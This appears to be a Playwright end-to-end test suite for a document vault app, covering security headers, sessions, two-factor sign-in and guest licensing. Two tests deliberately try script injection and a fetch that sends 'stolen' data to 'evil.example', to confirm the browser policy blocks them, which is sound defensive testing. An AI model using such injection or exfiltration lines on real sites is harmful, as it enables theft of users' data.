import { createHash } from "node:crypto";
import { expect, test } from "@playwright/test";
import { totpAt, totpCounter } from "../../src/server/crypto";
import { pdfFile, row, textFile, toast } from "./helpers";
import { advance, mailedCode, mailTo, openServer, OWNER, reset, SERVER, sweep } from "./remote-helpers";

/**
 * The connected mode: the page as a real server hosts it, with the access
 * server and a real SQL database behind it. One server for all these tests,
 * so they run one after the other, each starting from an empty server.
 */
test.describe.configure({ mode: "serial" });

test.beforeEach(async ({ request }) => {
  await reset(request);
});

/** Calls the API from inside the page, as the page's own code does: same site, cookies included. */
const api = (page: import("@playwright/test").Page, method: string, path: string, body?: unknown) =>
  page.evaluate(
    async ([m, p, b]) => {
      const reads = m === "GET";
      const response = await fetch(p as string, { method: m as string, credentials: "same-origin", headers: { "x-ndf-vault": "1", ...(reads ? {} : { "content-type": "application/json" }) }, body: reads ? undefined : JSON.stringify(b ?? {}) });
      return { status: response.status, body: await response.json().catch(() => null) };
    },
    [method, path, body ?? null] as const,
  );

test.describe("what the server tells the browser", () => {
  test("the page runs under a policy that forbids inline scripts, framing and other sites, and it runs without tripping it", async ({ page, request }) => {
    const refused: string[] = [];
    page.on("console", (m) => /Content Security Policy|Refused to/i.test(m.text()) && refused.push(m.text()));
    page.on("pageerror", (e) => refused.push(String(e)));
    const response = await request.get(`${SERVER}/`);
    const policy = response.headers()["content-security-policy"];
    expect(policy).toContain("default-src 'none'");
    expect(policy).toContain("script-src 'self'");
    expect(policy).toContain("connect-src 'self'");
    expect(policy).toContain("frame-ancestors 'none'");
    expect(response.headers()["x-frame-options"]).toBe("DENY");
    expect(response.headers()["x-content-type-options"]).toBe("nosniff");
    expect(response.headers()["referrer-policy"]).toBe("no-referrer");
    // The page holds no script and no style of its own: everything comes from files.
    const html = await response.text();
    expect(html).not.toMatch(/<script(?![^>]*\bsrc=)/);
    expect(html).not.toMatch(/<style/);
    // And each file is named with its fingerprint: the browser refuses one that was altered on the way or swapped on the server.
    for (const [, path, seal] of html.matchAll(/(?:src|href)="(\/app\.[^"]+)" integrity="(sha384-[^"]+)"/g)) {
      const bytes = await (await request.get(`${SERVER}${path}`)).body();
      expect(`sha384-${createHash("sha384").update(bytes).digest("base64")}`, path).toBe(seal);
    }
    expect([...html.matchAll(/integrity="sha384-/g)]).toHaveLength(2);
    expect(response.headers()["cross-origin-resource-policy"]).toBe("same-origin");

    await openServer(page);
    await expect(page.locator("#vault-root")).not.toBeEmpty();
    await page.waitForTimeout(500);
    expect(refused).toEqual([]);
  });

  test("a script that someone managed to inject does not run", async ({ page }) => {
    await openServer(page);
    const ran = await page.evaluate(async () => {
      const w = window as unknown as { __injected?: number };
      const inline = document.createElement("script");
      inline.textContent = "window.__injected = 1";
      document.body.appendChild(inline);
      const foreign = document.createElement("script");
      foreign.src = "https://evil.example/x.js";
      document.body.appendChild(foreign);
      const image = document.createElement("img");
      image.setAttribute("onerror", "window.__injected = 2");
      image.src = "data:image/png;base64,broken";
      document.body.appendChild(image);
      // The browser's inspector, which the test speaks through, is exempt from the policy for the
      // length of its own call. A timer runs later, as the page's own code: that is what gets judged.
      const evaluated = await new Promise<boolean>((resolve) =>
        setTimeout(() => {
          try {
            // eslint-disable-next-line no-eval
            (0, eval)("window.__injected = 3");
            resolve(true);
          } catch {
            resolve(false);
          }
        }, 0),
      );
      const built = await new Promise<boolean>((resolve) =>
        setTimeout(() => {
          try {
            // eslint-disable-next-line no-new-func
            new Function("window.__injected = 4")();
            resolve(true);
          } catch {
            resolve(false);
          }
        }, 0),
      );
      await new Promise((r) => setTimeout(r, 300));
      return { injected: w.__injected ?? null, evaluated, built };
    });
    expect(ran).toEqual({ injected: null, evaluated: false, built: false });
  });

  test("the page cannot send what it holds to another site", async ({ page }) => {
    await openServer(page);
    const reached = await page.evaluate(async () => {
      try {
        await fetch("https://evil.example/collect", { method: "POST", body: "stolen", mode: "no-cors" });
        return true;
      } catch {
        return false;
      }
    });
    expect(reached).toBe(false);
  });
});

test.describe("before anyone signs in", () => {
  test("nothing of the vault exists: no shell, no stored data, no demonstration", async ({ page }) => {
    await openServer(page);
    await expect(page.locator("#vault-root")).not.toBeEmpty();
    await expect(page.locator("#vault-main")).toHaveCount(0);
    await expect(page.locator("[data-access-console]")).toHaveCount(0);
    expect(await page.evaluate(() => typeof (window as unknown as { __ndfDemo?: unknown }).__ndfDemo)).toBe("undefined");
    // The owner's console answers nobody.
    for (const path of ["/api/admin/overview", "/api/admin/applications", "/api/admin/licenses", "/api/admin/settings", "/api/admin/log", "/api/portal/room"]) {
      expect((await api(page, "GET", path)).status, path).toBe(401);
    }
    expect((await api(page, "GET", "/api/me")).body).toEqual({ me: null });
    expect((await api(page, "GET", "/api/public")).body).toMatchObject({ service: "ndf-vault", demo: false });
  });

  test("a deep link into the vault leads nowhere without a session", async ({ page }) => {
    await openServer(page, "access-requests");
    await expect(page.locator("#vault-main")).toHaveCount(0);
    await openServer(page, "folder-legal");
    await expect(page.locator("#vault-main")).toHaveCount(0);
  });
});

test.describe("a session", () => {
  test("lives in a cookie that scripts cannot read, and the owner is not in until the second step is done", async ({ page, request }) => {
    await openServer(page);
    const start = await api(page, "POST", "/api/auth/start", { email: OWNER });
    expect(start.status).toBe(200);
    const verified = await api(page, "POST", "/api/auth/verify", { challengeId: start.body.challengeId, code: await mailedCode(request, OWNER) });
    expect(verified.body.me).toMatchObject({ role: "owner", stage: "totp-enroll" });
    // The browser holds the session; the page's own code cannot see it.
    expect(await page.evaluate(() => document.cookie)).not.toContain("ndfv");
    const cookies = await page.context().cookies(SERVER);
    expect(cookies.find((c) => c.name === "ndfv")).toMatchObject({ httpOnly: true, sameSite: "Lax" });
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(403);

    const setup = await api(page, "POST", "/api/auth/totp/setup");
    const enabled = await api(page, "POST", "/api/auth/totp/enable", { code: await totpAt(setup.body.secret, totpCounter(Date.now())) });
    expect(enabled.body.recoveryCodes).toHaveLength(8);
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(200);

    // Signed in, a reload shows the owner's vault, and the console inside it.
    await page.reload();
    await expect(page.locator("#vault-main")).toBeVisible();
    await page.evaluate(() => void (window.location.hash = "#access"));
    await expect(page.locator("[data-access-console]")).toBeVisible();
    // Connected, the console does not say it is a demonstration.
    await expect(page.locator("[data-demo-notice]")).toHaveCount(0);

    // Signing out ends it at once, here and on the server.
    expect((await api(page, "POST", "/api/auth/signout")).status).toBe(200);
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(401);
    await page.reload();
    await expect(page.locator("#vault-main")).toHaveCount(0);
  });

  test("a request without the vault header is refused, even from the page itself", async ({ page }) => {
    await openServer(page);
    const bare = await page.evaluate(async () => (await fetch("/api/auth/start", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "a@x.test" }) })).status);
    expect(bare).toBe(403);
  });
});

/** Signs the owner in from nothing: the code by email, then the authenticator app, set up on the spot. */
async function signInOwner(page: import("@playwright/test").Page, request: import("@playwright/test").APIRequestContext): Promise<{ secret: string; recoveryCodes: string[] }> {
  await openServer(page, "", { lang: "en" });
  const start = await api(page, "POST", "/api/auth/start", { email: OWNER });
  await api(page, "POST", "/api/auth/verify", { challengeId: start.body.challengeId, code: await mailedCode(request, OWNER) });
  const setup = await api(page, "POST", "/api/auth/totp/setup");
  const enabled = await api(page, "POST", "/api/auth/totp/enable", { code: await totpAt(setup.body.secret, totpCounter(Date.now())) });
  expect(enabled.status).toBe(200);
  await page.reload();
  await expect(page.locator("#vault-main")).toBeVisible();
  return { secret: setup.body.secret, recoveryCodes: enabled.body.recoveryCodes };
}

/** Signs in again an owner whose authenticator app is already set up, at whatever time the server's clock says. */
async function signInOwnerAgain(page: import("@playwright/test").Page, request: import("@playwright/test").APIRequestContext, secret: string, serverNow: string): Promise<void> {
  const start = await api(page, "POST", "/api/auth/start", { email: OWNER });
  const verified = await api(page, "POST", "/api/auth/verify", { challengeId: start.body.challengeId, code: await mailedCode(request, OWNER) });
  // The mailbox alone is not enough any more.
  expect(verified.body.me).toMatchObject({ role: "owner", stage: "totp" });
  expect((await api(page, "GET", "/api/admin/overview")).status).toBe(403);
  const passed = await api(page, "POST", "/api/auth/totp", { code: await totpAt(secret, totpCounter(Date.parse(serverNow))) });
  expect(passed.body.me).toMatchObject({ role: "owner", stage: "ready" });
}

const GUEST = { email: "avery.chen@northlight.test", name: "Avery Chen", company: "Northlight Pictures", title: "SVP, Acquisitions", category: "studio", message: "We are assessing the saga for our slate and would like to review the overview and the production plan.", referral: "", invitationCode: "", answers: {}, lang: "en", website: "", elapsedMs: 9000 };

/** Reads a document's bytes from inside the page, as the reader does, and says what came back. */
const fetchDocument = (page: import("@playwright/test").Page, id: string, options: { header?: boolean; download?: boolean } = {}) =>
  page.evaluate(
    async ([documentId, header, download]) => {
      const response = await fetch(`/api/portal/documents/${documentId}/content${download ? "?download=1" : ""}`, { credentials: "same-origin", headers: header ? { "x-ndf-vault": "1" } : {} });
      const bytes = new Uint8Array(await response.arrayBuffer());
      const digest = response.ok ? Array.from(new Uint8Array(await crypto.subtle.digest("SHA-256", bytes)), (b) => b.toString(16).padStart(2, "0")).join("") : "";
      return { status: response.status, size: bytes.length, sha256: digest, type: response.headers.get("content-type"), cache: response.headers.get("cache-control"), disposition: response.headers.get("content-disposition"), policy: response.headers.get("content-security-policy"), sniff: response.headers.get("x-content-type-options"), opening: response.headers.get("x-opening-code") };
    },
    [id, options.header !== false, options.download === true] as const,
  );

test.describe("from a request to an open document", () => {
  test("a stranger asks, the owner is told and decides, the guest reads what the license covers, and loses it the moment it is withdrawn", async ({ page, request, browser }) => {
    test.setTimeout(90_000);
    await signInOwner(page, request);

    // The owner puts two documents in the vault and publishes them: one for every guest, one for partners only.
    await page.evaluate(() => void (window.location.hash = "#folder-legal"));
    await page.locator("#vault-main").getByRole("button", { name: "Upload" }).first().click();
    const upload = page.getByRole("dialog");
    await upload.locator("#upload-input").setInputFiles([await pdfFile("Project overview.pdf", 2), textFile("Term sheet.txt", "Draft terms, for partners only.")]);
    await upload.locator("#upload-folder").selectOption("legal");
    await upload.locator("button[type=submit]").click();
    await expect(row(page, "Project overview")).toBeVisible();
    for (const [name, level] of [["Project overview.pdf", "1"], ["Term sheet.txt", "3"]] as const) {
      await page.getByRole("button", { name: `Actions for ${name}` }).click();
      await page.getByRole("menuitem", { name: "Publish to the room" }).click();
      const publish = page.getByRole("dialog", { name: "Publish to the room" });
      // Connected, the dialog does not say it is a demonstration.
      await expect(publish).not.toContainText("Demonstration");
      await publish.locator("#publish-level").selectOption(level);
      await publish.locator("#publish-protection").selectOption("view");
      await publish.locator("button[type=submit]").click();
      await expect(toast(page).last()).toContainText("1 document published to the room");
      await expect(publish).toBeHidden();
    }
    const listed = (await api(page, "GET", "/api/admin/documents")).body.documents as { id: string; name: string; level: number; stored: boolean; sha256: string; size: number }[];
    expect(listed.map((d) => [d.name, d.level, d.stored]).sort()).toEqual([["Project overview", 1, true], ["Term sheet", 3, true]]);
    const overviewDoc = listed.find((d) => d.name === "Project overview")!;
    const termSheet = listed.find((d) => d.name === "Term sheet")!;

    // A stranger, in a browser of their own.
    const guestContext = await browser.newContext();
    const guest = await guestContext.newPage();
    await openServer(guest, "", { lang: "en" });
    const applied = await api(guest, "POST", "/api/apply", GUEST);
    expect(applied.status).toBe(200);
    const confirmed = await api(guest, "POST", "/api/auth/verify", { challengeId: applied.body.challengeId, code: await mailedCode(request, GUEST.email) });
    expect(confirmed.body).toMatchObject({ kind: "application", status: { status: "pending" } });
    // Asking for access opens nothing.
    expect((await api(guest, "GET", "/api/portal/room")).status).toBe(401);

    // The owner is told by email, and finds the request in the queue with its importance worked out.
    const told = await mailTo(request, OWNER);
    expect(told.some((m) => m.text.includes("Northlight Pictures"))).toBe(true);
    const queue = (await api(page, "GET", "/api/admin/applications")).body.queue as { id: string; email: string; priority: number; band: string; score: { rule: string; points: number }[] }[];
    expect(queue).toHaveLength(1);
    expect(queue[0]).toMatchObject({ email: GUEST.email });
    expect(queue[0].priority).toBeGreaterThan(0);
    // The importance is explained, rule by rule, not just given.
    expect(queue[0].score.map((part) => part.rule)).toEqual(expect.arrayContaining(["base", "category"]));
    const approved = await api(page, "POST", `/api/admin/applications/${queue[0].id}/approve`, { typeId: "type_guest" });
    expect(approved.status).toBe(200);
    const licenseId = approved.body.licenseId as string;

    // The guest is told, signs in with a code, and must accept the terms before seeing anything.
    expect((await mailTo(request, GUEST.email)).length).toBeGreaterThanOrEqual(2);
    const start = await api(guest, "POST", "/api/auth/start", { email: GUEST.email });
    const session = await api(guest, "POST", "/api/auth/verify", { challengeId: start.body.challengeId, code: await mailedCode(request, GUEST.email) });
    expect(session.body.me).toMatchObject({ role: "guest", stage: "agreements" });
    expect((await api(guest, "GET", "/api/portal/room")).status).toBe(403);
    const accepted = await api(guest, "POST", "/api/portal/agreements", { versions: Object.fromEntries((session.body.me.agreements as { kind: string; version: string }[]).map((a) => [a.kind, a.version])) });
    expect(accepted.body.me).toMatchObject({ stage: "ready" });

    // The room holds what the license covers, and nothing says the rest exists.
    const room = (await api(guest, "GET", "/api/portal/room")).body as { documents: { id: string; name: string }[]; license: { level: number } };
    expect(room.license.level).toBe(1);
    expect(room.documents.map((d) => d.name)).toEqual(["Project overview"]);
    expect(JSON.stringify(room)).not.toContain("Term sheet");

    // The document arrives whole, for reading only, uncacheable, and unable to run as a page.
    const opened = await fetchDocument(guest, overviewDoc.id);
    expect(opened).toMatchObject({ status: 200, size: overviewDoc.size, sha256: overviewDoc.sha256, type: "application/pdf", cache: "no-store, private", sniff: "nosniff" });
    expect(opened.disposition).toMatch(/^inline;/);
    expect(opened.policy).toContain("sandbox");
    expect(opened.opening).toMatch(/\S{6,}/);
    // Not as a download: the license says reading only.
    expect((await fetchDocument(guest, overviewDoc.id, { download: true })).status).toBe(403);
    // Not by its address alone, as a link pasted in a browser would ask for it.
    expect((await fetchDocument(guest, overviewDoc.id, { header: false })).status).toBe(403);
    // What is above the license answers exactly as what does not exist.
    const above = await fetchDocument(guest, termSheet.id);
    const missing = await fetchDocument(guest, "doc_does_not_exist");
    expect(above.status).toBe(404);
    expect(missing.status).toBe(404);
    // And the owner's side stays closed to a guest.
    expect((await api(guest, "GET", "/api/admin/applications")).status).toBe(403);
    expect((await api(guest, "GET", "/api/admin/documents")).status).toBe(403);

    // The owner sees the opening, with the code the reader's copy carries.
    const log = (await api(page, "GET", "/api/admin/log?group=documents")).body.entries as { action: string; detail: Record<string, unknown> }[];
    expect(log.some((e) => e.action === "document.opened" && e.detail.code === opened.opening)).toBe(true);
    expect((await api(page, "POST", "/api/admin/log/verify")).body).toMatchObject({ ok: true });

    // Withdrawn: the very next request is refused, without waiting for anything to expire.
    expect((await api(page, "POST", `/api/admin/licenses/${licenseId}/revoke`, { reason: "End of the review." })).status).toBe(200);
    expect((await api(guest, "GET", "/api/portal/room")).status).toBe(401);
    expect((await fetchDocument(guest, overviewDoc.id)).status).toBe(401);
    expect((await api(guest, "GET", "/api/me")).body).toEqual({ me: null });
    await guestContext.close();
  });

  test("a license ends when its time is up, and the guest is warned before", async ({ page, request, browser }) => {
    test.setTimeout(60_000);
    const { secret } = await signInOwner(page, request);
    const issued = await api(page, "POST", "/api/admin/licenses", { mode: "email", typeId: "type_guest", email: GUEST.email, name: GUEST.name, company: GUEST.company });
    expect(issued.status).toBe(200);
    const license = issued.body.licenses[0] as { id: string; expiresAt: string | null };

    const guestContext = await browser.newContext();
    const guest = await guestContext.newPage();
    await openServer(guest, "", { lang: "en" });
    const start = await api(guest, "POST", "/api/auth/start", { email: GUEST.email });
    const session = await api(guest, "POST", "/api/auth/verify", { challengeId: start.body.challengeId, code: await mailedCode(request, GUEST.email) });
    await api(guest, "POST", "/api/portal/agreements", { versions: Object.fromEntries((session.body.me.agreements as { kind: string; version: string }[]).map((a) => [a.kind, a.version])) });
    const me = (await api(guest, "GET", "/api/me")).body.me as { license: { expiresAt: string; status: string } };
    expect(me.license.status).toBe("active");
    const ends = Date.parse(me.license.expiresAt);
    expect(ends).toBeGreaterThan(Date.now());

    // Three days before the end, the schedule sends the reminder, once.
    const before = (await mailTo(request, GUEST.email)).length;
    await advance(request, ends - Date.now() - 2 * 86_400_000);
    await sweep(request);
    await sweep(request);
    const after = await mailTo(request, GUEST.email);
    expect(after.length).toBe(before + 1);
    expect(after.at(-1)!.subject).toMatch(/ends|expire/i);

    // Past the end, the session is worth nothing, whether or not the schedule has run.
    const { now } = await advance(request, 3 * 86_400_000);
    expect((await api(guest, "GET", "/api/portal/room")).status).toBe(401);
    await sweep(request);
    // A month has gone by: the owner's own session has ended too, and coming back takes both steps.
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(401);
    await signInOwnerAgain(page, request, secret, now);
    const state = (await api(page, "GET", `/api/admin/licenses/${license.id}`)).body as { license: { status: string } };
    expect(state.license.status).toBe("expired");
    await guestContext.close();
  });
});

test.describe("through the screens, on a real server", () => {
  test("the owner signs in for the first time, sets up the second step, and comes back with it; a guest comes in beside", async ({ page, request, browser }) => {
    test.setTimeout(120_000);
    await openServer(page, "", { lang: "en" });
    // Nobody is anyone yet: the page is the entrance, in its brand, not the vault.
    await expect(page.locator("[data-entrance-brand]")).toBeVisible();
    await page.locator("#enter-signin").click();
    await page.fill("#signin-email", OWNER);
    await page.locator("#signin-send").click();
    await expect(page.locator("[data-signin-step=code]")).toBeVisible();
    // On a real server nothing says where the code can be read: it went out by email.
    await expect(page.locator("#demo-mailbox")).toHaveCount(0);
    await page.fill("#signin-code", await mailedCode(request, OWNER));
    await page.locator("#signin-code-submit").click();

    // First time: the mailbox alone does not open the room. The authenticator app is set up on the spot.
    await expect(page.locator("[data-owner-step=totp-enroll]")).toBeVisible();
    await expect(page.locator("#vault-main")).toHaveCount(0);
    const secret = ((await page.locator("[data-totp-secret]").textContent()) ?? "").replace(/\s/g, "");
    expect(secret).toMatch(/^[A-Z2-7]{32}$/);
    await page.fill("#signin-totp-new", "000000");
    await page.locator("#signin-totp-enable").click();
    await expect(page.getByText(/not right|not accepted/i).first()).toBeVisible();
    await page.fill("#signin-totp-new", await totpAt(secret, totpCounter(Date.now())));
    await page.locator("#signin-totp-enable").click();
    // The recovery codes are shown once, and the way on stays shut until the owner says they are kept.
    await expect(page.locator("[data-owner-step=recovery-codes]")).toBeVisible();
    await expect(page.locator("#signin-codes-continue")).toBeDisabled();
    await page.locator("#signin-codes-saved").check();
    await page.locator("#signin-codes-continue").click();
    await expect(page.locator("#vault-main")).toBeVisible();
    await page.evaluate(() => void (window.location.hash = "#access"));
    await expect(page.locator("[data-access-console]")).toBeVisible();
    // The list of what to do before going live knows the second step is done, and that this is a real server.
    await expect(page.locator("[data-readiness]")).toContainText("Your sign-in has a second step");
    await expect(page.locator("[data-readiness]")).not.toContainText("No server is connected");

    // The owner lets someone in, from the console's own dialog.
    await page.evaluate(() => void (window.location.hash = "#access-licenses"));
    await page.getByRole("button", { name: "Issue a license" }).click();
    const issue = page.getByRole("dialog");
    await issue.locator("#issue-email").fill(GUEST.email);
    await issue.locator("button[type=submit]").click();
    await expect(issue).toBeHidden();
    await expect(page.locator("[data-access-console]")).toContainText(GUEST.email);

    // The guest, in a browser of their own, through the same entrance.
    const guestContext = await browser.newContext();
    const guest = await guestContext.newPage();
    await openServer(guest, "signin", { lang: "en" });
    await guest.fill("#signin-email", GUEST.email);
    await guest.locator("#signin-send").click();
    await guest.fill("#signin-code", await mailedCode(request, GUEST.email));
    await guest.locator("#signin-code-submit").click();
    await guest.locator("#agree-terms").check();
    await guest.locator("#agree-nda").check();
    await guest.locator("#agree-continue").click();
    await expect(guest.getByRole("heading", { name: /^Welcome/ })).toBeVisible();
    // A guest's page holds nothing of the owner's vault.
    await expect(guest.locator("#vault-main")).toHaveCount(0);
    await guest.evaluate(() => void (window.location.hash = "#access"));
    await expect(guest.locator("[data-access-console]")).toHaveCount(0);

    // The owner signs out, and comes back: the code by email, then the app.
    await page.getByRole("button", { name: /Admin|Account|owner/i }).last().click();
    await page.getByRole("menuitem", { name: "Sign out" }).click();
    await expect(page.locator("#vault-main")).toHaveCount(0);
    const { now } = await advance(request, 31_000);
    await page.evaluate(() => void (window.location.hash = "#signin"));
    await page.fill("#signin-email", OWNER);
    await page.locator("#signin-send").click();
    await page.fill("#signin-code", await mailedCode(request, OWNER));
    await page.locator("#signin-code-submit").click();
    await expect(page.locator("[data-owner-step=totp]")).toBeVisible();
    await page.fill("#signin-totp", await totpAt(secret, totpCounter(Date.parse(now))));
    await page.locator("#signin-totp-submit").click();
    await expect(page.locator("#vault-main")).toBeVisible();
    await guestContext.close();
  });
});
